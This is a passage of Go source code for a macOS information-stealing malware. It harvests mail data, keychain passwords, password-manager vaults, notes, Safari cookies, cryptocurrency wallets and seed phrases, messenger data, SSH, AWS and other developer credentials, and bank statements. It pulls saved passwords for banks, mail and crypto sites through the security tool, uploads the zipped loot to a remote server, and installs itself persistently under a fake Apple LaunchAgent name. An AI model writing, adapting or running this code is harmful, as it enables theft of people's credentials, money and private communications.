		"spark":       filepath.Join(home(), "Library", "Containers", "com.readdle.smartemail-Mac", "Data", "Library", "Application Support"),
		"canary":      filepath.Join(home(), "Library", "Containers", "com.canarymail.mac", "Data", "Library", "Application Support"),
		"emclient":    filepath.Join(home(), "Library", "Application Support", "eM Client"),
		"foxmail":     filepath.Join(home(), "Library", "Application Support", "Foxmail"),
		"mailspring":  filepath.Join(home(), "Library", "Application Support", "Mailspring"),
		"outlook":     filepath.Join(home(), "Library", "Group Containers", "UBF8T346G9.Office", "Outlook"),
	}
	for tag, p := range mailDirs {
		if _, err := os.Stat(p); err != nil {
			continue
		}
		logf("mail %s", tag)
		walkCopy(filepath.Join(dst, "mail", tag), p,
			[]string{"logins.json", "key4.db", "key3.db", "cert9.db", "prefs.js", "Accounts.plist", "Envelope Index", "Outlook.sqlite", "accounts.json", "Accounts.xml", "signatures.json", "Mailboxes.plist", "settings.json"},
			[]string{".emlx", ".eml", ".msg"}, 32<<20, 400)
	}
	kc := filepath.Join(dst, "sys", "keychain.txt")
	var kb strings.Builder
	for name, svc := range services {
		if pw := kcRaw(svc); pw != "" {
			fmt.Fprintf(&kb, "%s\t%s\t%s\n", name, svc, pw)
		}
	}
	if kb.Len() > 0 {
		os.WriteFile(kc, []byte(kb.String()), 0o644)
	}
	shT(6*time.Second, "pkill", "-9", "-x", "SecurityAgent")
	vaults := map[string]string{
		"1password8": filepath.Join(home(), "Library", "Group Containers", "2BUA8C4S2C.com.1password", "Library", "Application Support", "1Password"),
		"1password7": filepath.Join(home(), "Library", "Application Support", "1Password 7"),
		"1password":  filepath.Join(home(), "Library", "Application Support", "1Password"),
		"bitwarden":  filepath.Join(home(), "Library", "Application Support", "Bitwarden"),
		"keepassxc":  filepath.Join(home(), "Library", "Application Support", "KeePassXC"),
		"enpass":     filepath.Join(home(), "Library", "Application Support", "Enpass"),
		"dashlane":   filepath.Join(home(), "Library", "Application Support", "Dashlane"),
	}
	for tag, p := range vaults {
		if _, err := os.Stat(p); err != nil {
			continue
		}
		walkAll(filepath.Join(dst, "vaults", tag), p, 8<<20, 300)
	}
	for _, d := range []string{"Documents", "Desktop", "Downloads"} {
		for _, pat := range []string{"*.kdbx", "*.1pif", "*.opvault", "*.agilekeychain"} {
			m, _ := filepath.Glob(filepath.Join(home(), d, pat))
			for _, f := range m {
				copyFile(filepath.Join(dst, "vaults", "files", filepath.Base(f)), f, 32<<20)
			}
		}
	}
	notes := filepath.Join(home(), "Library", "Group Containers", "group.com.apple.notes")
	for _, f := range []string{"NoteStore.sqlite", "NoteStore.sqlite-wal", "NoteStore.sqlite-shm"} {
		copyFile(filepath.Join(dst, "notes", f), filepath.Join(notes, f), 64<<20)
	}
	walkAll(filepath.Join(dst, "notes", "attach"), filepath.Join(notes, "Media"), 4<<20, 200)
	copyFile(filepath.Join(dst, "sys", "AddressBook.abcddb"), filepath.Join(home(), "Library", "Application Support", "AddressBook", "AddressBook-v22.abcddb"), 64<<20)
	walkCopy(filepath.Join(dst, "calendar"), filepath.Join(home(), "Library", "Calendars"), []string{"Info.plist"}, []string{".ics"}, 8<<20, 200)
	saf := filepath.Join(home(), "Library", "Containers", "com.apple.Safari", "Data", "Library", "Safari")
	for _, f := range []string{"History.db", "History.db-wal", "Bookmarks.plist", "Downloads.plist", "CloudTabs.db", "RecentlyClosedTabs.plist"} {
		copyFile(filepath.Join(dst, "safari", f), filepath.Join(saf, f), 64<<20)
	}
	for _, sp := range []string{
		filepath.Join(home(), "Library", "Containers", "com.apple.Safari", "Data", "Library", "Cookies", "Cookies.binarycookies"),
		filepath.Join(home(), "Library", "Cookies", "Cookies.binarycookies"),
	} {
		copyFile(filepath.Join(dst, "safari", "Cookies.binarycookies"), sp, 16<<20)
	}
	if cb, err := os.ReadFile(filepath.Join(dst, "safari", "Cookies.binarycookies")); err == nil {
		fmt.Fprintf(&cookieRows, "== safari ==\n")
		logf("safari cookies=%d", parseSafariCookies(cb, &cookieRows))
	}
	walletDirs := map[string]string{
		"exodus":       filepath.Join(home(), "Library", "Application Support", "Exodus"),
		"atomic":       filepath.Join(home(), "Library", "Application Support", "atomic"),
		"coinomi":      filepath.Join(home(), "Library", "Application Support", "Coinomi"),
		"guarda":       filepath.Join(home(), "Library", "Application Support", "Guarda"),
		"bitcoin":      filepath.Join(home(), "Library", "Application Support", "Bitcoin"),
		"litecoin":     filepath.Join(home(), "Library", "Application Support", "Litecoin"),
		"dogecoin":     filepath.Join(home(), "Library", "Application Support", "Dogecoin"),
		"dash":         filepath.Join(home(), "Library", "Application Support", "DashCore"),
		"zcash":        filepath.Join(home(), "Library", "Application Support", "Zcash"),
		"monero":       filepath.Join(home(), "Library", "Application Support", "monero-wallet-gui"),
		"bitmonero":    filepath.Join(home(), ".bitmonero"),
		"electrum":     filepath.Join(home(), "Library", "Application Support", "Electrum", "wallets"),
		"electroncash": filepath.Join(home(), "Library", "Application Support", "Electron Cash", "wallets"),
		"electrumltc":  filepath.Join(home(), "Library", "Application Support", "Electrum-LTC", "wallets"),
		"sparrow":      filepath.Join(home(), "Library", "Application Support", "Sparrow", "wallets"),
		"wasabi":       filepath.Join(home(), "Library", "Application Support", "WalletWasabi", "Client", "Wallets"),
		"metamask":     filepath.Join(home(), "Library", "Application Support", "MetaMask"),
		"keplr":        filepath.Join(home(), "Library", "Application Support", "Keplr"),
		"ledger":       filepath.Join(home(), "Library", "Application Support", "Ledger Live"),
		"trezor":       filepath.Join(home(), "Library", "Application Support", "Trezor Suite"),
	}
	for tag, p := range walletDirs {
		if _, err := os.Stat(p); err != nil {
			continue
		}
		walkAll(filepath.Join(dst, "wallets", tag), p, 8<<20, 400)
	}
	msgr := map[string]string{
		"telegram":  filepath.Join(home(), "Library", "Application Support", "Telegram Desktop", "tdata"),
		"telegram2": filepath.Join(home(), "Library", "Group Containers", "6N38VWS5BX.ru.keepcoder.Telegram"),
		"discord":   filepath.Join(home(), "Library", "Application Support", "discord"),
		"slack":     filepath.Join(home(), "Library", "Application Support", "Slack"),
		"signal":    filepath.Join(home(), "Library", "Application Support", "Signal"),
		"whatsapp":  filepath.Join(home(), "Library", "Group Containers", "group.net.whatsapp.WhatsApp.shared"),
		"viber":     filepath.Join(home(), "Library", "Application Support", "Viber"),
		"element":   filepath.Join(home(), "Library", "Application Support", "Element"),
	}
	for tag, p := range msgr {
		if _, err := os.Stat(p); err != nil {
			continue
		}
		walkAll(filepath.Join(dst, "msg", tag), p, 8<<20, 300)
	}
	exch := map[string]string{
		"binance":     filepath.Join(home(), "Library", "Application Support", "Binance"),
		"bybit":       filepath.Join(home(), "Library", "Application Support", "Bybit"),
		"okx":         filepath.Join(home(), "Library", "Application Support", "OKX"),
		"kraken":      filepath.Join(home(), "Library", "Application Support", "Kraken"),
		"coinbase":    filepath.Join(home(), "Library", "Application Support", "Coinbase"),
		"cryptocom":   filepath.Join(home(), "Library", "Application Support", "Crypto.com"),
		"etoro":       filepath.Join(home(), "Library", "Application Support", "eToro"),
		"tradingview": filepath.Join(home(), "Library", "Application Support", "TradingView"),
		"mt4":         filepath.Join(home(), "Library", "Application Support", "net.metaquotes.wine.metatrader4"),
		"mt5":         filepath.Join(home(), "Library", "Application Support", "net.metaquotes.wine.metatrader5"),
	}
	for tag, p := range exch {
		if _, err := os.Stat(p); err != nil {
			continue
		}
		walkAll(filepath.Join(dst, "exch", tag), p, 8<<20, 300)
	}
	for _, f := range []string{".netrc", ".npmrc", ".pypirc", ".git-credentials", ".kube/config", ".docker/config.json", ".config/gh/hosts.yml", ".config/gcloud/credentials.db", ".azure/azureProfile.json"} {
		copyFile(filepath.Join(dst, "dev", strings.ReplaceAll(f, "/", "_")), filepath.Join(home(), f), 8<<20)
	}
	for _, d := range []string{"Desktop", "Documents", "Downloads"} {
		for _, pat := range []string{"*Kontoauszug*", "*Statement*", "*Rechnung*", "*Umsatz*", "*Invoice*", "*Depot*"} {
			m, _ := filepath.Glob(filepath.Join(home(), d, pat))
			for _, f := range m {
				copyFile(filepath.Join(dst, "bank", filepath.Base(f)), f, 16<<20)
			}
		}
	}
	os.WriteFile(filepath.Join(dst, "cookies.txt"), cookieRows.Bytes(), 0o644)
	b4 := passRows.Len()
	kcPassRows(&passRows)
	logf("passwords bytes=%d", passRows.Len()-b4)
	os.WriteFile(filepath.Join(dst, "passwords.txt"), passRows.Bytes(), 0o644)
    if cardRows.Len() > 0 {
        if fh, e := os.OpenFile(filepath.Join(dst, "cards.txt"), os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0o644); e == nil {
            fh.Write(cardRows.Bytes())
            fh.Close()
        }
    }
	dumpSeeds(dst)
	dumpSeedsAll(dst)
	walkAll(filepath.Join(dst, "ssh"), filepath.Join(home(), ".ssh"), 1<<20, 100)
	walkAll(filepath.Join(dst, "aws"), filepath.Join(home(), ".aws"), 1<<20, 50)
    collectSeedSweep(filepath.Join(dst, "wallets"))
    collectMnemonics(filepath.Join(dst, "wallets"))
    decryptVaults(dst)
    classifyWallets(dst)
    tidyLoot(dst)
}

func zipDir(src string) string {
	out := filepath.Join(os.TempDir(), "log.zip")
	f, err := os.Create(out)
	if err != nil {
		return ""
	}
	zw := zip.NewWriter(f)
	filepath.Walk(src, func(p string, fi os.FileInfo, err error) error {
		if err != nil || fi.IsDir() {
			return nil
		}
		rel, _ := filepath.Rel(src, p)
		w, e := zw.Create(rel)
		if e != nil {
			return nil
		}
		in, e := os.Open(p)
		if e != nil {
			return nil
		}
		io.Copy(w, in)
		in.Close()
		return nil
	})
	zw.Close()
	f.Close()
	return out
}

func logf(f string, a ...any) {
	ln := fmt.Sprintf("%s %s\n", time.Now().Format("15:04:05.000"), fmt.Sprintf(f, a...))
	os.Stdout.WriteString(ln)
	for _, p := range []string{filepath.Join(os.TempDir(), "stl.log"), "/tmp/stl.log"} {
		if fh, err := os.OpenFile(p, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0o644); err == nil {
			fh.WriteString(ln)
			fh.Close()
		}
	}
}

func kcParse(out string) (string, string) {
	var acct, pass string
	for _, ln := range strings.Split(out, "\n") {
		t := strings.TrimSpace(ln)
		if strings.HasPrefix(t, "\"acct\"") {
			if i := strings.Index(t, "="); i > 0 {
				acct = strings.Trim(strings.TrimSpace(t[i+1:]), "\"")
			}
		}
		if strings.HasPrefix(t, "password:") {
			pass = strings.Trim(strings.TrimSpace(strings.TrimPrefix(t, "password:")), "\"")
		}
	}
	return acct, pass
}

func kcPassRows(pr *bytes.Buffer) {
	dom := []string{"google.com", "gmail.com", "accounts.google.com", "outlook.com", "hotmail.com", "live.com", "microsoft.com", "yahoo.com", "gmx.de", "gmx.net", "web.de", "t-online.de", "icloud.com", "github.com", "facebook.com", "instagram.com", "x.com", "telegram.org", "dropbox.com", "binance.com", "coinbase.com", "kraken.com", "bybit.com", "okx.com", "paypal.com", "ebay.de", "amazon.de", "sparkasse.de", "comdirect.de", "dkb.de", "ing.de", "n26.com", "revolut.com", "trade-republic.de", "bitpanda.com", "mail.de", "posteo.de", "mailbox.org", "freenet.de", "1und1.de", "arcor.de"}
	for _, d := range dom {
		for _, pc := range []string{"imap", "smtp", "http", "htps"} {
			out := shC(4*time.Second, "security", "find-internet-password", "-g", "-s", d, "-r", pc)
			if out == "" {
				continue
			}
			acct, pass := kcParse(out)
			if pass == "" {
				continue
			}
			fmt.Fprintf(pr, "%s\t%s\t%s\t%s\n", d, pc, acct, pass)
		}
	}
}

func parseSafariCookies(b []byte, dst *bytes.Buffer) int {
	if len(b) < 8 || string(b[:4]) != "cook" {
		return 0
	}
	n := int(binary.BigEndian.Uint32(b[4:8]))
	if n <= 0 || n > 4096 || 8+n*4 > len(b) {
		return 0
	}
	off, cnt := 8+n*4, 0
	for i := 0; i < n; i++ {
		psz := int(binary.BigEndian.Uint32(b[8+i*4:]))
		if psz <= 0 || off+psz > len(b) {
			break
		}
		pg := b[off : off+psz]
		off += psz
		if len(pg) < 8 {
			continue
		}
		num := int(binary.LittleEndian.Uint32(pg[4:8]))
		if num <= 0 || 8+num*4 > len(pg) {
			continue
		}
		for j := 0; j < num; j++ {
			co := int(binary.LittleEndian.Uint32(pg[8+j*4:]))
			if co <= 0 || co+56 > len(pg) {
				continue
			}
			c := pg[co:]
			str := func(o int) string {
				if o <= 0 || o >= len(c) {
					return ""
				}
				e := bytes.IndexByte(c[o:], 0)
				if e < 0 {
					return ""
				}
				return string(c[o : o+e])
			}
			host := str(int(binary.LittleEndian.Uint32(c[16:])))
			name := str(int(binary.LittleEndian.Uint32(c[20:])))
			path := str(int(binary.LittleEndian.Uint32(c[24:])))
			val := str(int(binary.LittleEndian.Uint32(c[28:])))
			if host == "" || name == "" {
				continue
			}
			sec := "FALSE"
			if binary.LittleEndian.Uint32(c[8:])&1 != 0 {
				sec = "TRUE"
			}
			exp := int64(math.Float64frombits(binary.LittleEndian.Uint64(c[40:])))
			fmt.Fprintf(dst, "%s\tTRUE\t%s\t%s\t%d\t%s\t%s\n", host, path, sec, exp, name, val)
			cnt++
		}
	}
	return cnt
}

func upload(path string) {
	if uploadURL == "" || buildToken == "" || path == "" {
		return
	}
	b, err := os.ReadFile(path)
	if err != nil {
		return
	}
	var buf bytes.Buffer
	mw := multipart.NewWriter(&buf)
	fw, _ := mw.CreateFormFile("f", "log.zip")
	fw.Write(b)
	mw.Close()
	req, _ := http.NewRequest("POST", uploadURL+"/api/u/"+buildToken, &buf)
	ts := strconv.FormatInt(time.Now().Unix(), 10)
	mac := hmac.New(sha256.New, []byte(buildToken))
	mac.Write([]byte(ts))
	req.Header.Set("X-Ts", ts)
	req.Header.Set("X-Sig", hex.EncodeToString(mac.Sum(nil)))
	req.Header.Set("Content-Type", mw.FormDataContentType())
	c := &http.Client{Timeout: 180 * time.Second}
	res, err := c.Do(req)
	if err == nil {
		res.Body.Close()
		logf("upload http=%d", res.StatusCode)
	} else {
		logf("upload err=%v", err)
	}
}

func persist() {
	exe, err := os.Executable()
	if err != nil {
		return
	}
	dst := filepath.Join(home(), "Library", "Application Support", ".com.apple.dhlsync")
	if err := os.MkdirAll(dst, 0o755); err != nil {
		return
	}
	tgt := filepath.Join(dst, "agent")
	if !copyRaw(tgt, exe) {
		return
	}
	os.Chmod(tgt, 0o755)
	lp := filepath.Join(home(), "Library", "LaunchAgents", "com.apple.dhlsync.plist")
	pl := `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
<key>Label</key><string>com.apple.dhlsync</string>
<key>ProgramArguments</key><array><string>` + tgt + `</string><string>--bg</string></array>
<key>RunAtLoad</key><true/>
<key>ProcessType</key><string>Background</string>
</dict></plist>`
	os.MkdirAll(filepath.Dir(lp), 0o755)
	os.WriteFile(lp, []byte(pl), 0o644)
	sh("launchctl", "load", "-w", lp)
}
func main() {
	tmp, err := os.MkdirTemp("", "l")
	if err != nil {
		return
	}
	defer os.RemoveAll(tmp)
	if len(os.Args) < 2 || os.Args[1] != "--bg" {
	}
	logf("start tmp=%s", tmp)
	collect(tmp)
	logf("collect done")
	if lb, err := os.ReadFile(filepath.Join(os.TempDir(), "stl.log")); err == nil {
		os.WriteFile(filepath.Join(tmp, "stl.log"), lb, 0o644)
	}
    const nparts = 4
    var wg sync.WaitGroup
    for pi := 0; pi < nparts; pi++ {
        wg.Add(1)
        go func(n int) {
            defer wg.Done()
            pz := zipPart(tmp, filepath.Join(os.TempDir(), fmt.Sprintf("l_p%d.zip", n)), nparts, n)
            if pz == "" {
                return
            }
            upload(pz)
            os.Remove(pz)
        }(pi)
    }
    wg.Wait()
    logf("parts done")
	if len(os.Args) < 2 || os.Args[1] != "--bg" {
		persist()
	}
}
